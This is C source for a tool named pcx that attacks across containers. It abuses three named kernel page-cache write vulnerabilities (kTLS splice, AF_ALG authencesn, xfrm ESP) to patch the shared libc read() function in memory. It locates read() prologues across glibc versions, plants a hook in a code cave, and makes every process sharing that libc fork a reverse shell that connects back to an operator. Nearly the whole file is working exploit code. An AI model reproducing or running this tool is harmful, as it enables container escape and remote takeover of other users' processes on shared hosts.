/*
 * pcx -- cross-container page-cache injection tool
 *
 * Learns the read()-prologue hook design from sgkdev/page_inject, with two
 * page-cache write backends integrated:
 *   - dirtywrap : CVE-2026-145930 (kTLS splice_to_socket page-cache write)
 *   - afalg     : CVE-2026-31431 (AF_ALG authencesn ESN rotation 4-byte write)
 *
 * Flow: parse our own libc.so.6 -> find read() prologue -> put a small hook
 * blob in libc's RX segment tail padding -> overwrite read()'s prologue with
 * a 5-byte E9 jump.  Every process in every container sharing that libc
 * inode trips the hook on its next read(): once per process the gate dword
 * flips, the hook fork()s a child that connects back and execs /bin/sh, and
 * the parent emulates the displaced prologue and returns to read()+N.
 *
 * Safety: backup of the original prologue is written before activation;
 * `restore` (or the `unhook` console command) writes it back and zeroes the
 * cave.  The on-disk file is never modified (page cache only).
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <elf.h>
#include <errno.h>
#include <fcntl.h>
#include <ifaddrs.h>
#include <limits.h>
#include <linux/if_alg.h>
#include <net/if.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <linux/netlink.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/select.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "hook_blob.h"
#include "revshell_blob.h"
#include "dirtyfrag_write4.h"

#ifndef SOL_TLS
#define SOL_TLS 282
#endif
#ifndef TCP_ULP
#define TCP_ULP 31
#endif
#ifndef TLS_TX
#define TLS_TX 1
#endif
#ifndef SOL_ALG
#define SOL_ALG 279
#endif
#ifndef ALG_SET_KEY
#define ALG_SET_KEY 1
#define ALG_SET_IV 2
#define ALG_SET_OP 3
#define ALG_SET_AEAD_ASSOCLEN 4
#define ALG_SET_AEAD_AUTHSIZE 5
#endif
#ifndef ALG_OP_DECRYPT
#define ALG_OP_DECRYPT 0
#endif
#ifndef SPLICE_F_MORE
#define SPLICE_F_MORE 4
#endif
#ifndef SO_RCVTIMEO
#define SO_RCVTIMEO 20
#endif

#define PCX_MAGIC 0x42584350u /* "PCXB" */
#define PCX_VERSION 1
#define PCX_DEFAULT_BACKUP "/tmp/pcx_backup.bin"
#define PCX_DEFAULT_PORT 4444
#define PCX_DEFAULT_MAX 254
#define PCX_MAX_SESS 512

enum { BACKEND_DW = 1, BACKEND_AFALG = 2, BACKEND_DIRTYFRAG = 3 };
enum {
    PROLOGUE_OLD_CMPB = 0,          /* 80 3d disp32 00 : cmpb $0, single_threaded(%rip) */
    PROLOGUE_GLIBC243_PUSH_RBP,     /* 55 48 63 ff 45 31 c9 : push rbp; movsxd; xor */
    PROLOGUE_TLS_FS,                /* 64 8b 04 25 ... : mov fs:[disp32] */
    PROLOGUE_OLD_CMPL,              /* 83 3d disp32 00 : cmpl $0, multiple_threads(%rip) */
    PROLOGUE_OLD_MULTITHREAD,       /* 48 8d 05 disp32 8b 00 85 c0 : lea; mov; test */
    PROLOGUE_GLIBC241_SUB,          /* 48 83 ec 10 48 63 ff ... : sub rsp; movsxd; xor... */
    PROLOGUE_ARCH_FS,               /* push rbp; movsxd; mov rbp,rsp; sub rsp; mov r10,fs; mov eax,[r10+..] */
};

#define HOOK_EMU_SLOT 40

/* Sentinel constants embedded in hook.S */
#define SEN_GATE_CMP  0xA1B2C3D4u
#define SEN_GATE_MOV  0xB1C2D3E4u
#define SEN_FAST_CMP  0xC1D2E3F4u
#define SEN_JMP_READ  0xD1E2F3A4u
#define SEN_IP        0x12345678u
#define SEN_PORT      0xA55Au
#define SEN_GATE_GEN  0x13579BDFu

struct layout {
    char path[PATH_MAX];
    int fd;
    uint8_t build_id[32];
    int build_id_len;

    uint64_t text_va, text_foff, text_size;
    uint64_t read_va, read_foff;
    int has_endbr;
    int hook_len;
    int prologue_kind;
    uint8_t tls_mov[8];
    uint8_t arch_emu[32];
    uint64_t single_thr_va;

    uint64_t cave_va, cave_foff, cave_size;
    uint64_t gate_va;

    uint64_t blob_len;
    uint32_t ip_le;
    uint16_t port_be;
};

struct pcx_backup {
    uint32_t magic;
    uint32_t version;
    char libc_path[256];
    uint64_t read_foff;
    uint64_t read_va;
    uint64_t cave_foff;
    uint64_t cave_va;
    uint64_t gate_va;
    uint32_t hook_len;
    uint32_t prologue_kind;
    uint32_t blob_len;
    uint32_t backend;
    uint8_t orig_prologue[32];
    uint8_t build_id[32];
    uint32_t build_id_len;
    uint32_t reserved;
};

static int verbose = 1;
static int g_backend = 0;
static char g_libc_path[PATH_MAX];
static char g_write_path[PATH_MAX];
static volatile sig_atomic_t g_stop = 0;
static int g_hook_active = 0;
static int g_k8s_active = 0;
static int do_k8s_restore(const char *backend_opt);
static char g_backup_path[PATH_MAX] = PCX_DEFAULT_BACKUP;

static void die(const char *msg) { fprintf(stderr, "[-] %s: %s\n", msg, strerror(errno)); exit(1); }

static int pread_full(int fd, void *buf, size_t len, off_t off)
{
    size_t done = 0;
    while (done < len) {
        ssize_t n = pread(fd, (char *)buf + done, len - done, off + (off_t)done);
        if (n < 0) { if (errno == EINTR) continue; return -1; }
        if (n == 0) return -1;
        done += (size_t)n;
    }
    return 0;
}

static uint64_t align_up(uint64_t x, uint64_t a) { return (x + a - 1) & ~(a - 1); }

/* ------------------------------------------------------------------ */
/* ELF parsing                                                        */
/* ------------------------------------------------------------------ */

static int find_symbol(int fd, const Elf64_Ehdr *eh, const char *want,
                       uint64_t *out_val, int *out_found)
{
    *out_found = 0;
    for (int i = 0; i < eh->e_shnum; i++) {
        Elf64_Shdr sh;
        off_t shoff = (off_t)eh->e_shoff + (off_t)i * eh->e_shentsize;
        if (pread_full(fd, &sh, sizeof(sh), shoff) < 0)
            return -1;
        if (sh.sh_type != SHT_DYNSYM)
            continue;
        if (sh.sh_link >= eh->e_shnum)
            continue;
        Elf64_Shdr str;
        off_t stroff = (off_t)eh->e_shoff + (off_t)sh.sh_link * eh->e_shentsize;
        if (pread_full(fd, &str, sizeof(str), stroff) < 0)
            return -1;
        if (sh.sh_entsize == 0)
            continue;
        size_t nsyms = sh.sh_size / sh.sh_entsize;
        char *strtab = malloc(str.sh_size);
        if (!strtab)
            return -1;
        if (pread_full(fd, strtab, str.sh_size, (off_t)str.sh_offset) < 0) {
            free(strtab);
            return -1;
        }
        for (size_t s = 1; s < nsyms; s++) {
            Elf64_Sym sym;
            if (pread_full(fd, &sym, sizeof(sym),
                           (off_t)sh.sh_offset + (off_t)s * sh.sh_entsize) < 0)
                break;
            if (sym.st_shndx == SHN_UNDEF || sym.st_value == 0)
                continue;
            if (sym.st_name >= str.sh_size)
                continue;
            if (strcmp(strtab + sym.st_name, want) == 0) {
                *out_val = sym.st_value;
                *out_found = 1;
                break;
            }
        }
        free(strtab);
        if (*out_found)
            return 0;
    }
    return 0;
}

static int read_build_id(int fd, const Elf64_Ehdr *eh, uint8_t *out, int *out_len)
{
    *out_len = 0;
    for (int i = 0; i < eh->e_shnum; i++) {
        Elf64_Shdr sh;
        off_t shoff = (off_t)eh->e_shoff + (off_t)i * eh->e_shentsize;
        if (pread_full(fd, &sh, sizeof(sh), shoff) < 0)
            return -1;
        if (sh.sh_type != SHT_NOTE)
            continue;
        uint8_t *buf = malloc(sh.sh_size ? sh.sh_size : 1);
        if (!buf)
            return -1;
        if (sh.sh_size && pread_full(fd, buf, sh.sh_size, (off_t)sh.sh_offset) < 0) {
            free(buf);
            return -1;
        }
        size_t off = 0;
        while (off + 12 <= sh.sh_size) {
            uint32_t namesz, descsz, type;
            memcpy(&namesz, buf + off, 4);
            memcpy(&descsz, buf + off + 4, 4);
            memcpy(&type, buf + off + 8, 4);
            size_t name_off = off + 12;
            size_t desc_off = name_off + align_up(namesz, 4);
            if (desc_off + descsz > sh.sh_size)
                break;
            if (type == NT_GNU_BUILD_ID && descsz > 0 && descsz <= 32) {
                memcpy(out, buf + desc_off, descsz);
                *out_len = (int)descsz;
                free(buf);
                return 0;
            }
            off = desc_off + align_up(descsz, 4);
        }
        free(buf);
    }
    return 0;
}

/* Find the executable padding after the RX PT_LOAD. */
static int find_cave(int fd, const Elf64_Ehdr *eh, const Elf64_Phdr *ph, int nph,
                     struct layout *L)
{
    int rx = -1;
    for (int i = 0; i < nph; i++) {
        if (ph[i].p_type == PT_LOAD && (ph[i].p_flags & PF_X)) { rx = i; break; }
    }
    if (rx < 0) return -1;
    L->text_va = ph[rx].p_vaddr;
    L->text_foff = ph[rx].p_offset;
    L->text_size = ph[rx].p_memsz;

    uint64_t rx_end_va = ph[rx].p_vaddr + ph[rx].p_memsz;
    uint64_t rx_end_foff = ph[rx].p_offset + ph[rx].p_filesz;
    uint64_t start_va = align_up(rx_end_va, 16);
    uint64_t page_end_va = align_up(rx_end_va, 4096);
    uint64_t end_va = page_end_va;
    uint64_t cave_foff = ph[rx].p_offset + (start_va - ph[rx].p_vaddr);
    uint64_t page_end_foff = ph[rx].p_offset + (page_end_va - ph[rx].p_vaddr);
    uint64_t end_foff = page_end_foff;
    for (int i = 0; i < nph; i++) {
        if (i == rx || ph[i].p_type != PT_LOAD) continue;
        if (ph[i].p_vaddr > rx_end_va && ph[i].p_vaddr < end_va)
            end_va = ph[i].p_vaddr;
        if (ph[i].p_offset > rx_end_foff && ph[i].p_offset < end_foff)
            end_foff = ph[i].p_offset;
    }
    uint64_t end_va_from_foff = ph[rx].p_vaddr + (end_foff - ph[rx].p_offset);
    if (end_va_from_foff < end_va)
        end_va = end_va_from_foff;
    if (end_va <= start_va)
        return -1;
    L->cave_va = start_va;
    L->cave_foff = cave_foff;
    L->cave_size = end_va - start_va;

    struct stat st;
    if (fstat(fd, &st) < 0) return -1;
    if (L->cave_foff + L->cave_size > (uint64_t)st.st_size)
        return -1;

    uint8_t *buf = malloc(L->cave_size);
    if (!buf) return -1;
    if (pread_full(fd, buf, L->cave_size, (off_t)L->cave_foff) < 0) {
        free(buf);
        return -1;
    }
    for (uint64_t i = 0; i < L->cave_size; i++) {
        if (buf[i] != 0) {
            free(buf);
            fprintf(stderr, "[-] text cave is not zero padding (nonzero at +0x%llx)\n"
                            "    libc may already be hooked: run 'pcx restore' (or 'pcx restore --clean <clean-libc>'\n"
                            "    if the backup file is gone)\n", (unsigned long long)i);
            return -1;
        }
    }
    free(buf);
    (void)eh;
    return 0;
}

static int find_gate(int fd, const Elf64_Phdr *ph, int nph, struct layout *L)
{
    (void)fd;
    int rw = -1;
    for (int i = 0; i < nph; i++) {
        if (ph[i].p_type == PT_LOAD && (ph[i].p_flags & PF_W)) {
            if (rw < 0 || ph[i].p_vaddr > ph[rw].p_vaddr) rw = i;
        }
    }
    if (rw < 0) return -1;
    uint64_t rw_end = ph[rw].p_vaddr + ph[rw].p_memsz;
    uint64_t page_end = align_up(rw_end, 4096);
    if (page_end - rw_end < 16) {
        fprintf(stderr, "[-] no writable slack at end of RW segment\n");
        return -1;
    }
    L->gate_va = page_end - 8;
    return 0;
}

static int discover_layout(const char *path, struct layout *L)
{
    memset(L, 0, sizeof(*L));
    snprintf(L->path, sizeof(L->path), "%s", path);
    int fd = open(path, O_RDONLY);
    if (fd < 0) { fprintf(stderr, "[-] open %s: %s\n", path, strerror(errno)); return -1; }
    L->fd = fd;

    Elf64_Ehdr eh;
    if (pread_full(fd, &eh, sizeof(eh), 0) < 0) { fprintf(stderr, "[-] read ehdr\n"); return -1; }
    if (memcmp(eh.e_ident, ELFMAG, SELFMAG) != 0 || eh.e_ident[EI_CLASS] != ELFCLASS64 ||
        eh.e_machine != EM_X86_64) {
        fprintf(stderr, "[-] not ELF64 x86-64\n");
        return -1;
    }

    Elf64_Phdr *ph = calloc(eh.e_phnum, sizeof(*ph));
    if (!ph) return -1;
    for (int i = 0; i < eh.e_phnum; i++) {
        if (pread_full(fd, &ph[i], sizeof(ph[i]),
                       (off_t)eh.e_phoff + (off_t)i * eh.e_phentsize) < 0) {
            fprintf(stderr, "[-] read phdr\n"); free(ph); return -1;
        }
    }
    if (find_cave(fd, &eh, ph, eh.e_phnum, L) < 0) {
        fprintf(stderr, "[-] cannot locate usable text cave\n"); free(ph); return -1;
    }
    if (find_gate(fd, ph, eh.e_phnum, L) < 0) { free(ph); return -1; }
    free(ph);

    read_build_id(fd, &eh, L->build_id, &L->build_id_len);

    uint64_t read_va = 0, st_va = 0;
    int found = 0, found_st = 0;
    if (find_symbol(fd, &eh, "read", &read_va, &found) < 0 || !found) {
        fprintf(stderr, "[-] read symbol not found in .dynsym\n");
        return -1;
    }
    find_symbol(fd, &eh, "__libc_single_threaded", &st_va, &found_st);
    L->read_va = read_va;
    if (L->read_va < L->text_va || L->read_va >= L->text_va + L->text_size) {
        fprintf(stderr, "[-] read symbol outside RX segment\n");
        return -1;
    }
    L->read_foff = L->text_foff + (L->read_va - L->text_va);

    uint8_t p[32];
    if (pread_full(fd, p, sizeof(p), (off_t)L->read_foff) < 0) return -1;
    int off = 0;
    if (p[0] == 0xf3 && p[1] == 0x0f && p[2] == 0x1e && p[3] == 0xfa) {
        L->has_endbr = 1;
        off = 4;
    }

    if (p[off] == 0x80 && p[off + 1] == 0x3d && p[off + 6] == 0x00) {
        L->prologue_kind = PROLOGUE_OLD_CMPB;
        L->hook_len = off + 7;
        int32_t disp;
        memcpy(&disp, p + off + 2, 4);
        L->single_thr_va = L->read_va + (uint64_t)off + 7 + (int64_t)disp;
        if (found_st && st_va != L->single_thr_va) {
            fprintf(stderr, "[-] __libc_single_threaded mismatch (sym 0x%llx vs prologue 0x%llx)\n",
                    (unsigned long long)st_va, (unsigned long long)L->single_thr_va);
            return -1;
        }
    } else if (p[off] == 0x83 && p[off + 1] == 0x3d && p[off + 6] == 0x00) {
        /* glibc 2.17 / 2.23: cmpl $0, __libc_multiple_threads(%rip) */
        L->prologue_kind = PROLOGUE_OLD_CMPL;
        L->hook_len = off + 7;
        int32_t disp;
        memcpy(&disp, p + off + 2, 4);
        L->single_thr_va = L->read_va + (uint64_t)off + 7 + (int64_t)disp;
    } else if (p[off] == 0x48 && p[off + 1] == 0x8d && p[off + 2] == 0x05 &&
               p[off + 7] == 0x8b && p[off + 8] == 0x00 &&
               p[off + 9] == 0x85 && p[off + 10] == 0xc0) {
        /* glibc 2.27: lea rax,[rip+multiple_threads]; mov eax,[rax]; test eax,eax */
        L->prologue_kind = PROLOGUE_OLD_MULTITHREAD;
        L->hook_len = off + 11;
        int32_t disp;
        memcpy(&disp, p + off + 3, 4);
        L->single_thr_va = L->read_va + (uint64_t)off + 7 + (int64_t)disp;
    } else if (p[off] == 0x48 && p[off + 1] == 0x83 && p[off + 2] == 0xec &&
               p[off + 3] == 0x10 && p[off + 4] == 0x48 && p[off + 5] == 0x63 &&
               p[off + 6] == 0xff && p[off + 7] == 0x45 && p[off + 8] == 0x31 &&
               p[off + 9] == 0xc9 && p[off + 10] == 0x45 && p[off + 11] == 0x31 &&
               p[off + 12] == 0xc0 && p[off + 13] == 0x6a && p[off + 14] == 0x00 &&
               p[off + 15] == 0x31 && p[off + 16] == 0xc9) {
        /* glibc 2.41+ thin wrapper: sub rsp,0x10; movslq rdi,rdi; xor r9d; xor r8d; push 0; xor ecx */
        L->prologue_kind = PROLOGUE_GLIBC241_SUB;
        L->hook_len = off + 17;
    } else if (p[off] == 0x55 && p[off + 1] == 0x48 && p[off + 2] == 0x63 &&
               p[off + 3] == 0xff && p[off + 4] == 0x48 && p[off + 5] == 0x89 &&
               p[off + 6] == 0xe5 && p[off + 7] == 0x48 && p[off + 8] == 0x83 &&
               p[off + 9] == 0xec && p[off + 10] == 0x10 && p[off + 11] == 0x64 &&
               p[off + 12] == 0x4c && p[off + 13] == 0x8b && p[off + 14] == 0x14 &&
               p[off + 15] == 0x25 && p[off + 20] == 0x41 && p[off + 21] == 0x8b &&
               p[off + 22] == 0x82) {
        /* newer glibc (2.43+/Arch): push rbp; movsxd; mov rbp,rsp; sub rsp,0x10;
           mov r10,fs:0x10; mov eax,[r10+disp] */
        L->prologue_kind = PROLOGUE_ARCH_FS;
        L->hook_len = off + 27;
        memcpy(L->arch_emu, p + off, 27);
    } else if (p[off] == 0x55 && p[off + 1] == 0x48 && p[off + 2] == 0x63 &&
               p[off + 3] == 0xff && p[off + 4] == 0x45 && p[off + 5] == 0x31 &&
               p[off + 6] == 0xc9) {
        L->prologue_kind = PROLOGUE_GLIBC243_PUSH_RBP;
        L->hook_len = off + 7;
    } else if (p[off] == 0x64 && p[off + 1] == 0x8b && p[off + 2] == 0x04 &&
               p[off + 3] == 0x25) {
        L->prologue_kind = PROLOGUE_TLS_FS;
        L->hook_len = off + 8;
        memcpy(L->tls_mov, p + off, 8);
    } else if (p[0] == 0xE9 || p[off] == 0xE9) {
        fprintf(stderr, "[-] read() already looks hooked (E9 jmp). Run 'pcx restore' first.\n");
        return -1;
    } else {
        fprintf(stderr, "[-] unrecognised read() prologue: ");
        for (int i = 0; i < 20; i++) fprintf(stderr, "%02x ", p[i]);
        fprintf(stderr, "\n    supported: cmpb (2.36/2.39), cmpl multiple_threads (2.17/2.23),\n"
                        "               lea+test multiple_threads (2.27), TLS fs mov (2.31/2.35),\n"
                        "               sub-rsp wrapper (2.41+), push+movsxd+xor (2.43)\n");
        return -1;
    }

    L->blob_len = hook_blob_len;
    if (L->blob_len > L->cave_size) {
        fprintf(stderr, "[-] text cave too small: need %llu, have %llu\n",
                (unsigned long long)L->blob_len, (unsigned long long)L->cave_size);
        return -1;
    }
    return 0;
}

static const char *prologue_name(int k)
{
    switch (k) {
    case PROLOGUE_OLD_CMPB: return "cmpb/single_threaded (glibc 2.36/2.39)";
    case PROLOGUE_OLD_CMPL: return "cmpl/multiple_threads (glibc 2.17/2.23)";
    case PROLOGUE_OLD_MULTITHREAD: return "lea+test/multiple_threads (glibc 2.27)";
    case PROLOGUE_GLIBC243_PUSH_RBP: return "push-rbp+movsxd+xor (glibc 2.43)";
    case PROLOGUE_TLS_FS: return "TLS fs mov (glibc 2.31/2.35)";
    case PROLOGUE_GLIBC241_SUB: return "sub-rsp wrapper (glibc 2.41+)";
    case PROLOGUE_ARCH_FS: return "TLS fs+frame (glibc 2.43+/Arch)";
    }
    return "?";
}

/* ------------------------------------------------------------------ */
/* Backend 1: DirtyWrap (CVE-2026-145930, kTLS splice page-cache write) */
/* ------------------------------------------------------------------ */

static const unsigned char dw_tls_crypto_info[40] = { 0x03, 0x03, 0x33 };

static int dw_make_socket(void)
{
    int s = socket(AF_INET, SOCK_STREAM, 0);
    if (s < 0) return -1;
    struct sockaddr_in sa;
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    sa.sin_port = 0;
    if (bind(s, (struct sockaddr *)&sa, sizeof(sa)) < 0) { close(s); return -1; }
    socklen_t sl = sizeof(sa);
    if (getsockname(s, (struct sockaddr *)&sa, &sl) < 0) { close(s); return -1; }
    if (connect(s, (struct sockaddr *)&sa, sizeof(sa)) < 0) { close(s); return -1; }
    if (setsockopt(s, IPPROTO_TCP, TCP_ULP, "tls", 3) < 0) { close(s); return -1; }
    if (setsockopt(s, SOL_TLS, TLS_TX, dw_tls_crypto_info, sizeof(dw_tls_crypto_info)) < 0) {
        close(s); return -1;
    }
    return s;
}

static int dw_probe(void)
{
    int s = socket(AF_INET, SOCK_STREAM, 0);
    if (s < 0) return -1;
    struct sockaddr_in sa;
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (bind(s, (struct sockaddr *)&sa, sizeof(sa)) < 0) { close(s); return -1; }
    socklen_t sl = sizeof(sa);
    if (getsockname(s, (struct sockaddr *)&sa, &sl) < 0) { close(s); return -1; }
    if (connect(s, (struct sockaddr *)&sa, sizeof(sa)) < 0) { close(s); return -1; }
    int rc = setsockopt(s, IPPROTO_TCP, TCP_ULP, "tls", 3);
    close(s);
    return rc; /* 0 = tls ULP available */
}

static int write_full(int fd, const void *buf, size_t n)
{
    const uint8_t *p = buf;
    while (n > 0) {
        ssize_t w = write(fd, p, n);
        if (w < 0) { if (errno == EINTR) continue; return -1; }
        p += w; n -= (size_t)w;
    }
    return 0;
}

static int send_full(int fd, const void *buf, size_t n, int flags)
{
    const uint8_t *p = buf;
    while (n > 0) {
        ssize_t w = send(fd, p, n, flags);
        if (w < 0) { if (errno == EINTR) continue; return -1; }
        p += w; n -= (size_t)w;
    }
    return 0;
}

static int dw_write(int fd, off_t file_off, const uint8_t *data, size_t len)
{
    int sock = dw_make_socket();
    if (sock < 0) { if (verbose) fprintf(stderr, "[-] dirtywrap: kTLS socket unavailable: %s\n", strerror(errno)); return -1; }
    int p[2], sp[2];
    if (pipe(p) < 0) { close(sock); return -1; }
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, sp) < 0) { close(sock); close(p[0]); close(p[1]); return -1; }

    size_t done = 0;
    int rc = 0;
    while (done < len) {
        size_t n = len - done;
        off_t page_left = 4096 - ((file_off + (off_t)done) % 4096);
        if (n > (size_t)page_left) n = (size_t)page_left;
        if (lseek(fd, file_off + (off_t)done, SEEK_SET) < 0) { rc = -1; break; }
        ssize_t r = splice(fd, NULL, p[1], NULL, n, 0);
        if (r != (ssize_t)n) { rc = -1; break; }
        r = splice(p[0], NULL, sock, NULL, n, SPLICE_F_MORE);
        if (r != (ssize_t)n) { rc = -1; break; }
        uint8_t filler[16];
        memset(filler, 'C', sizeof(filler));
        if (write_full(sp[0], filler, sizeof(filler)) < 0) { rc = -1; break; }
        r = splice(sp[1], NULL, p[1], NULL, sizeof(filler), 0);
        if (r != (ssize_t)sizeof(filler)) { rc = -1; break; }
        r = splice(p[0], NULL, sock, NULL, sizeof(filler), SPLICE_F_MORE);
        if (r != (ssize_t)sizeof(filler)) { rc = -1; break; }
        if (send_full(sock, data + done, n, MSG_MORE) < 0) { rc = -1; break; }
        (void)send(sock, "Z", 1, 0);
        uint8_t drain[65536];
        while (recv(sock, drain, sizeof(drain), MSG_DONTWAIT) > 0)
            ;
        done += n;
    }
    close(sp[0]); close(sp[1]); close(p[0]); close(p[1]); close(sock);
    return rc;
}

/* ------------------------------------------------------------------ */
/* Backend 2: Copy Fail (CVE-2026-31431, AF_ALG authencesn 4-byte write) */
/* ------------------------------------------------------------------ */

struct pcx_af_alg_iv { uint32_t ivlen; uint8_t iv[0]; };

static const uint8_t pcx_alg_key[40] = {
    0x08, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x10,
    0,0,0,0, 0,0,0,0, 0,0,0,0, 0,0,0,0,
    0,0,0,0, 0,0,0,0, 0,0,0,0, 0,0,0,0,
};

static int cve_write4(void *addr, uint32_t value)
{
    int sk = -1, op = -1, ret = -1;
    int pfd[2] = { -1, -1 };

    struct sockaddr_alg sa;
    memset(&sa, 0, sizeof(sa));
    sa.salg_family = AF_ALG;
    strcpy((char *)sa.salg_type, "aead");
    strcpy((char *)sa.salg_name, "authencesn(hmac(sha256),cbc(aes))");

    sk = socket(AF_ALG, SOCK_SEQPACKET, 0);
    if (sk < 0) goto out;
    if (bind(sk, (struct sockaddr *)&sa, sizeof(sa)) < 0) goto out;
    if (setsockopt(sk, SOL_ALG, ALG_SET_KEY, pcx_alg_key, 40) < 0) goto out;
    if (setsockopt(sk, SOL_ALG, ALG_SET_AEAD_AUTHSIZE, NULL, 4) < 0) goto out;
    op = accept(sk, NULL, NULL);
    if (op < 0) goto out;

    uint8_t val_bytes[4];
    memcpy(val_bytes, &value, 4);
    uint8_t aad[8] = { 0, 0, 0, 0, val_bytes[0], val_bytes[1], val_bytes[2], val_bytes[3] };
    struct iovec iov = { .iov_base = aad, .iov_len = 8 };

    union {
        struct cmsghdr align;
        uint8_t buf[CMSG_SPACE(4) + CMSG_SPACE(sizeof(struct pcx_af_alg_iv) + 16) + CMSG_SPACE(4)];
    } cbuf;
    memset(&cbuf, 0, sizeof(cbuf));

    struct msghdr msg;
    memset(&msg, 0, sizeof(msg));
    msg.msg_iov = &iov;
    msg.msg_iovlen = 1;
    msg.msg_control = cbuf.buf;
    msg.msg_controllen = sizeof(cbuf.buf);

    struct cmsghdr *cm = CMSG_FIRSTHDR(&msg);
    cm->cmsg_level = SOL_ALG;
    cm->cmsg_type = ALG_SET_OP;
    cm->cmsg_len = CMSG_LEN(4);
    *(int *)CMSG_DATA(cm) = ALG_OP_DECRYPT;

    cm = CMSG_NXTHDR(&msg, cm);
    cm->cmsg_level = SOL_ALG;
    cm->cmsg_type = ALG_SET_IV;
    cm->cmsg_len = CMSG_LEN(sizeof(struct pcx_af_alg_iv) + 16);
    ((struct pcx_af_alg_iv *)CMSG_DATA(cm))->ivlen = 16;

    cm = CMSG_NXTHDR(&msg, cm);
    cm->cmsg_level = SOL_ALG;
    cm->cmsg_type = ALG_SET_AEAD_ASSOCLEN;
    cm->cmsg_len = CMSG_LEN(4);
    *(int *)CMSG_DATA(cm) = 8;

    if (sendmsg(op, &msg, MSG_MORE) < 0) goto out;

    if (pipe(pfd) < 0) goto out;
    struct iovec iovd = { .iov_base = addr, .iov_len = 4 };
    if (vmsplice(pfd[1], &iovd, 1, 0) != 4) goto out;
    if (splice(pfd[0], NULL, op, NULL, 4, 0) != 4) goto out;

    uint8_t rb[256];
    (void)recv(op, rb, sizeof(rb), 0);
    ret = 0;
out:
    if (pfd[0] >= 0) { close(pfd[0]); close(pfd[1]); }
    if (op >= 0) close(op);
    if (sk >= 0) close(sk);
    return ret;
}

static int afalg_probe(void)
{
    struct sockaddr_alg sa;
    memset(&sa, 0, sizeof(sa));
    sa.salg_family = AF_ALG;
    strcpy((char *)sa.salg_type, "aead");
    strcpy((char *)sa.salg_name, "authencesn(hmac(sha256),cbc(aes))");
    int sk = socket(AF_ALG, SOCK_SEQPACKET, 0);
    if (sk < 0) return -1;
    int rc = -1;
    if (bind(sk, (struct sockaddr *)&sa, sizeof(sa)) == 0 &&
        setsockopt(sk, SOL_ALG, ALG_SET_KEY, pcx_alg_key, 40) == 0 &&
        setsockopt(sk, SOL_ALG, ALG_SET_AEAD_AUTHSIZE, NULL, 4) == 0) {
        int op = accept(sk, NULL, NULL);
        if (op >= 0) { close(op); rc = 0; }
    }
    close(sk);
    return rc;
}

static int afalg_write(int fd, off_t file_off, const uint8_t *data, size_t len)
{
    off_t end = file_off + (off_t)len;
    off_t w = file_off & ~(off_t)3;
    while (w < end) {
        off_t page = w & ~(off_t)4095;
        size_t poff = (size_t)(w - page);
        void *m = mmap(NULL, 4096, PROT_READ, MAP_PRIVATE, fd, page);
        if (m == MAP_FAILED) return -1;
        volatile uint8_t touch = ((volatile uint8_t *)m)[poff];
        (void)touch;
        uint32_t val;
        memcpy(&val, (char *)m + poff, 4);
        for (int k = 0; k < 4; k++) {
            off_t pos = w + k;
            if (pos >= file_off && pos < end)
                ((uint8_t *)&val)[k] = data[pos - file_off];
        }
        int rc = cve_write4((char *)m + poff, val);
        if (rc == 0) {
            uint32_t rb;
            memcpy(&rb, (char *)m + poff, 4);
            if (rb != val) rc = -1;
        }
        munmap(m, 4096);
        if (rc != 0) return -1;
        w += 4;
    }
    return 0;
}

/* ------------------------------------------------------------------ */
/* Backend dispatch                                                    */
/* ------------------------------------------------------------------ */

/* ------------------------------------------------------------------ */
/* Backend 3: Dirty Frag (CVE-2026-43284, xfrm ESP page-cache write)   */
/* ------------------------------------------------------------------ */

static int dirtyfrag_probe(void)
{
    pid_t p = fork();
    if (p < 0)
        return -1;
    if (p == 0) {
        if (unshare(CLONE_NEWUSER | CLONE_NEWNET) < 0)
            _exit(1);
        int sk = socket(AF_NETLINK, SOCK_RAW, NETLINK_XFRM);
        if (sk < 0)
            _exit(2);
        close(sk);
        _exit(0);
    }
    int st = 0;
    if (waitpid(p, &st, 0) < 0)
        return -1;
    return (WIFEXITED(st) && WEXITSTATUS(st) == 0) ? 0 : -1;
}

static int dirtyfrag_write(int fd, off_t file_off, const uint8_t *data, size_t len)
{
    if (!g_write_path[0]) {
        errno = ENOENT;
        return -1;
    }
    off_t end = file_off + (off_t)len;
    off_t w = file_off & ~(off_t)3;
    size_t nwords = 0;
    for (off_t t = w; t < end; t += 4)
        nwords++;
    if (nwords == 0)
        return 0;
    struct df_write_req *reqs = calloc(nwords, sizeof(*reqs));
    if (!reqs)
        return -1;
    size_t idx = 0;
    for (off_t t = w; t < end; t += 4) {
        uint8_t tmp[4];
        if (pread_full(fd, tmp, 4, t) < 0) {
            free(reqs);
            return -1;
        }
        for (int k = 0; k < 4; k++) {
            off_t pos = t + k;
            if (pos >= file_off && pos < end)
                tmp[k] = data[pos - file_off];
        }
        /* ESP writes ESN seq_hi big-endian into the page */
        reqs[idx].offset = t;
        reqs[idx].value = ((uint32_t)tmp[0] << 24) | ((uint32_t)tmp[1] << 16) |
                          ((uint32_t)tmp[2] << 8) | (uint32_t)tmp[3];
        idx++;
    }
    int rc = dirtyfrag_write4_batch(g_write_path, reqs, (int)nwords);
    free(reqs);
    return rc;
}

static int probe_backend(int which)
{
    if (which == BACKEND_DW) return dw_probe();
    if (which == BACKEND_AFALG) return afalg_probe();
    if (which == BACKEND_DIRTYFRAG) return dirtyfrag_probe();
    return -1;
}

static const char *backend_name(int b)
{
    return b == BACKEND_DW ? "dirtywrap"
         : b == BACKEND_AFALG ? "afalg"
         : b == BACKEND_DIRTYFRAG ? "dirtyfrag" : "?";
}

static const char *backend_cve(int b)
{
    return b == BACKEND_DW ? "CVE-2026-145930 (Dirty Wrap)"
         : b == BACKEND_AFALG ? "CVE-2026-31431 (Copy Fail)"
         : b == BACKEND_DIRTYFRAG ? "CVE-2026-43284 (Dirty Frag)" : "?";
}
